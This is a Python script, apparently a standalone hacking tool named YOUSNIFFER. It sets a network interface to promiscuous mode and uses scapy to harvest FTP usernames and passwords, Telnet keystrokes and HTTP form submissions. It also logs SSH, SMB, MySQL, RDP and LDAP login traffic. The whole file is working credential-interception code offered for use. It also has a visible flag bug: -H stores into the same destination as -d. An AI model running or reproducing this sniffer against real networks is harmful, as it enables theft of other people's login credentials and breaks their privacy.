#!/usr/bin/env python3
import argparse
import subprocess
import socket
import threading
from scapy.all import sniff, IP, TCP, Raw
from colorama import init, Fore, Style, Back
import sys
import os

# Initialize colorama for cross-platform colored output
init(autoreset=True)

# Suppress stderr
sys.stderr = open(os.devnull, 'w')

def set_promiscuous(iface):
    """Enable promiscuous mode on interface"""
    try:
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'promisc', 'on'], 
                      check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except subprocess.CalledProcessError:
        pass

def print_banner():
    """Print the banner (equivalent to figlet)"""
    banner = """
    ░
    """
    print(Fore.BLUE + Style.BRIGHT + banner)
    print("-" * 65)
    print(Fore.LIGHTBLUE_EX + Style.BRIGHT + "        YOUSNIFFER - Network Credential Sniffer")
    print(Fore.RED + Style.BRIGHT + "                Developed by Rupesh Ray Bhar")
    print("-" * 65)

def capture_http_and_https_packets(iface, filter_func=None):
    """Capture HTTP and HTTPS packets"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + f"[*] Sniffing HTTP & HTTPS traffic on {iface}......")
    print("")
    
    def process_packet(pkt):
        if filter_func and not filter_func(pkt):
            return
            
        if TCP in pkt and Raw in pkt:
            body = bytes(pkt[Raw].load).decode('utf-8', errors='ignore') if pkt[Raw].load else ""
            
            # HTTP Detection (Port 80)
            if pkt[TCP].dport == 80 or pkt[TCP].sport == 80:
                if body.startswith(("GET", "POST", "PUT")):
                    print(Fore.GREEN + Style.BRIGHT + "[+] HTTP Request Detected:")
                    print(body.split('\n')[:10])  # First 10 lines
                    
                    if "application/x-www-form-urlencoded" in body:
                        print(Fore.RED + Style.BRIGHT + "[+] Form Data Detected!")
                        print(body.split('\n')[-1])
                    print("-" * 100)
            
            # HTTPS Detection (Port 443)
            elif pkt[TCP].dport == 443 or pkt[TCP].sport == 443:
                print(Fore.CYAN + Style.BRIGHT + "[+] Encrypted HTTPS Packet Detected:")
                print(f"From: {pkt[IP].src} --> {pkt[IP].dst}")
                print(f"Encrypted payload length: {len(pkt[Raw].load) if pkt[Raw].load else 0} bytes")
                if pkt[Raw].load:
                    print(bytes(pkt[Raw].load).decode('utf-8', errors='ignore').split('\n')[0])
                print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 80 or tcp port 443", store=0)

def capture_FTP_passwords(iface):
    """Capture FTP passwords"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + "[+]Sniffing FTP Credentials......")
    print("")
    
    def process_packet(pkt):
        if IP in pkt and TCP in pkt and Raw in pkt and (pkt[TCP].dport == 21 or pkt[TCP].sport == 21):
            body = bytes(pkt[Raw].load).decode('utf-8', errors='ignore').strip()
            if body.startswith(('USER', 'PASS')):
                print(f"From {pkt[IP].src} --> {pkt[IP].dst}")
            
            if body.startswith('USER'):
                print(Fore.YELLOW + Style.BRIGHT + f"[+] FTP Username Detected: {body}")
            elif body.startswith('PASS'):
                print(Fore.RED + Style.BRIGHT + f"[+] FTP Password Detected: {body}")
                print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 21", store=0)

def capture_TELNET_passwords(iface):
    """Capture Telnet passwords"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + "[+] Sniffing Telnet Credentials......")
    print(Fore.LIGHTBLUE_EX + "NOTE: This may show each character two times")
    
    buffer = ""
    def process_packet(pkt):
        nonlocal buffer
        if IP in pkt and TCP in pkt and Raw in pkt and (pkt[TCP].dport == 23 or pkt[TCP].sport == 23):
            body = bytes(pkt[Raw].load).decode('utf-8', errors='ignore')
            
            for ch in body:
                if 32 <= ord(ch) <= 126:  # printable characters
                    buffer += ch
                elif ch in ('\n', '\r'):  # Enter pressed
                    if buffer:
                        print(Fore.GREEN + Style.BRIGHT + f"[Captured] {buffer}")
                        print(Fore.CYAN + f"From {pkt[IP].src} --> {pkt[IP].dst}")
                        print("Telnet Login Detected")
                        print("-" * 100)
                        buffer = ""
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 23", store=0)

def capture_ssh_passwords(iface):
    """Capture SSH passwords"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + "[+] Sniffing ssh Credentials but Remember it is encrypted......")
    print("")
    
    def process_packet(pkt):
        if IP in pkt and TCP in pkt and Raw in pkt and (pkt[TCP].dport == 22 or pkt[TCP].sport == 22):
            print(Fore.RED + Style.BRIGHT + "[*]SSH Login Detected")
            body = bytes(pkt[Raw].load).decode('utf-8', errors='ignore').strip()
            print(f"From {pkt[IP].src} --> {pkt[IP].dst}")
            print(Fore.CYAN + f"Payload Size: {len(pkt[Raw].load)} bytes")
            if pkt[Raw].load:
                print(bytes(pkt[Raw].load).decode('utf-8', errors='ignore').split('\n')[0])
            print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 22", store=0)

def capture_smb_passwords(iface):
    """Capture SMB passwords"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + "[+] Sniffing SMB Crenddentials but Remember its is encrypted......")
    print("")
    
    def process_packet(pkt):
        if IP in pkt and TCP in pkt and Raw in pkt and (pkt[TCP].dport == 445 or pkt[TCP].sport == 445):
            if pkt[Raw].load and b'NTLMSSP' in pkt[Raw].load:
                print(Fore.RED + Style.BRIGHT + "[*] SMB Login Detected")
                print(f"From {pkt[IP].src} --> {pkt[IP].dst}")
                print(Fore.CYAN + f"Payload Size: {len(pkt[Raw].load)} bytes")
                print(bytes(pkt[Raw].load).decode('utf-8', errors='ignore').split('\n')[0])
                print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 445", store=0)

def capture_mysql_passwords(iface):
    """Capture MYSQL passwords"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + "[+] Sniffing MYSQL Credentials but Remember it is encrypted......")
    print("")
    
    def process_packet(pkt):
        if IP in pkt and TCP in pkt and Raw in pkt and (pkt[TCP].dport == 3306 or pkt[TCP].sport == 3306):
            if pkt[Raw].load and b'mysql_native_password' in pkt[Raw].load:
                print(Fore.RED + Style.BRIGHT + "[*] MYSQL Login Detected")
                print(f"From {pkt[IP].src} --> {pkt[IP].dst}")
                print(Fore.CYAN + f"Payloads Size: {len(pkt[Raw].load)} bytes")
                print(bytes(pkt[Raw].load).decode('utf-8', errors='ignore'))
                print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 3306", store=0)

def capture_rdp_passwords(iface):
    """Capture RDP passwords"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + "[+] Sniffing RDP Credentials but Remember it is encrypted......")
    print("")
    
    def process_packet(pkt):
        if IP in pkt and TCP in pkt and Raw in pkt and (pkt[TCP].dport == 3389 or pkt[TCP].sport == 3389):
            print(Fore.RED + Style.BRIGHT + "[*] RDP Login Detected")
            print(f"From {pkt[IP].src} --> {pkt[IP].dst}")
            print(Fore.CYAN + f"Payloads Size: {len(pkt[Raw].load)} bytes")
            print(bytes(pkt[Raw].load).decode('utf-8', errors='ignore'))
            print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 3389", store=0)

def capture_ldap_passwords(iface):
    """Capture LDAP packets"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + f"[+] Sniffing LDAP packets on interface: {iface}......")
    
    def process_packet(pkt):
        if IP in pkt and TCP in pkt and Raw in pkt and (pkt[TCP].dport == 389 or pkt[TCP].sport == 389):
            payload = bytes(pkt[Raw].load).decode('utf-8', errors='ignore').strip()
            print(Fore.YELLOW + Style.BRIGHT + "[*] LDAP Packet Detected!")
            print(f"From: {pkt[IP].src} --> {pkt[IP].dst}")
            print(Fore.CYAN + f"Payload Size: {len(payload)} bytes")
            print(payload)
            print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 389", store=0)

def capture_https_traffic_with_domain(iface):
    """Capture HTTPS traffic with domain name"""
    set_promiscuous(iface)
    print(Fore.GREEN + Style.BRIGHT + "[+] Sniffing HTTPS traffic with Domain Name but it can be slow so be Patient (Capture Internal Hostname)......")
    print("")
    
    def process_packet(pkt):
        if TCP in pkt and (pkt[TCP].dport == 443 or pkt[TCP].sport == 443):
            print(Fore.CYAN + Style.BRIGHT + "[+] Encrypted HTTPS Packet Detected:")
            print(f"From: {pkt[IP].src} --> {pkt[IP].dst}")
            try:
                domain = socket.gethostbyaddr(pkt[IP].dst)[0]
            except:
                domain = "N/A"
            print(Fore.YELLOW + Style.BRIGHT + f"Domain Name:  {domain}")
            print(f"Encrypted payload length: {len(pkt[Raw].load) if Raw in pkt and pkt[Raw].load else 0} bytes")
            if Raw in pkt and pkt[Raw].load:
                print(bytes(pkt[Raw].load).decode('utf-8', errors='ignore').split('\n')[0])
            print("-" * 100)
    
    sniff(iface=iface, prn=process_packet, filter="tcp port 443", store=0)

def main():
    parser = argparse.ArgumentParser(
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description="""YOUSNIFFER - Network Credential Sniffer""",
        epilog="""
Examples:
  sudo python3 yousniffer.py -i eth0 -a
  sudo python3 yousniffer.py -i eth0 -p ftp
  sudo python3 yousniffer.py -i eth0 -H
                                                         Note: Run it with sudo or with root user"""
    )
    
    parser.add_argument('-i', '--interface', required=True, help='Specify Interface')
    parser.add_argument('-p', '--Pass-Cap', help='Capture Password of these ports (Eg: FTP, SSH, TELNET, SMB, MYSQL, RDP,LDAP )')
    parser.add_argument('-a', '--all', action='store_true', help='Capture all protocols packets & login attempt On Your Network')
    parser.add_argument('-H', '--H', action='store_true', dest='domain', help='Capture HTTP and HTTPS Traffic')
    parser.add_argument('-d', '--domain', action='store_true', help='Capture HTTPS Traffic with Internal Domain Host Name (Not recommended)')
    
    args = parser.parse_args()
    
    if not any(vars(args).values()):
        print("Use -h for help")
        return
    
    iface = args.interface
    
    print_banner()
    
    # HTTPS traffic with domain name
    if args.domain:
        capture_https_traffic_with_domain(iface)
    
    # Capture HTTP/HTTPS traffic
    elif args.H:
        capture_http_and_https_packets(iface)
    
    # Capture specific protocol passwords
    elif args.Pass_Cap:
        protocol = args.Pass_Cap.lower()
        if protocol == 'ftp':
            capture_FTP_passwords(iface)
        elif protocol == 'telnet':
            capture_TELNET_passwords(iface)
        elif protocol == 'ssh':
            capture_ssh_passwords(iface)
        elif protocol == 'smb':
            capture_smb_passwords(iface)
        elif protocol == 'mysql':
            capture_mysql_passwords(iface)
        elif protocol == 'rdp':
            capture_rdp_passwords(iface)
        elif protocol == 'ldap':
            capture_ldap_passwords(iface)
    
    # Capture all protocols
    elif args.all:
        print(Fore.BLUE + Style.BRIGHT + "[+] Sniffing All Protocols (FTP, SSH, TELNET, SMB, MYSQL, RDP, LDAP)......")
        
        threads = []
        threads.append(threading.Thread(target=capture_FTP_passwords, args=(iface,)))
        threads.append(threading.Thread(target=capture_TELNET_passwords, args=(iface,)))
        threads.append(threading.Thread(target=capture_ssh_passwords, args=(iface,)))
        threads.append(threading.Thread(target=capture_smb_passwords, args=(iface,)))
        threads.append(threading.Thread(target=capture_mysql_passwords, args=(iface,)))
        threads.append(threading.Thread(target=capture_rdp_passwords, args=(iface,)))
        threads.append(threading.Thread(target=capture_ldap_passwords, args=(iface,)))
        threads.append(threading.Thread(target=capture_http_and_https_packets, args=(iface,)))
        
        for t in threads:
            t.start()
        for t in threads:
            t.join()
    
    else:
        print("ERROR: Missing Options")

if __name__ == "__main__":
    main()
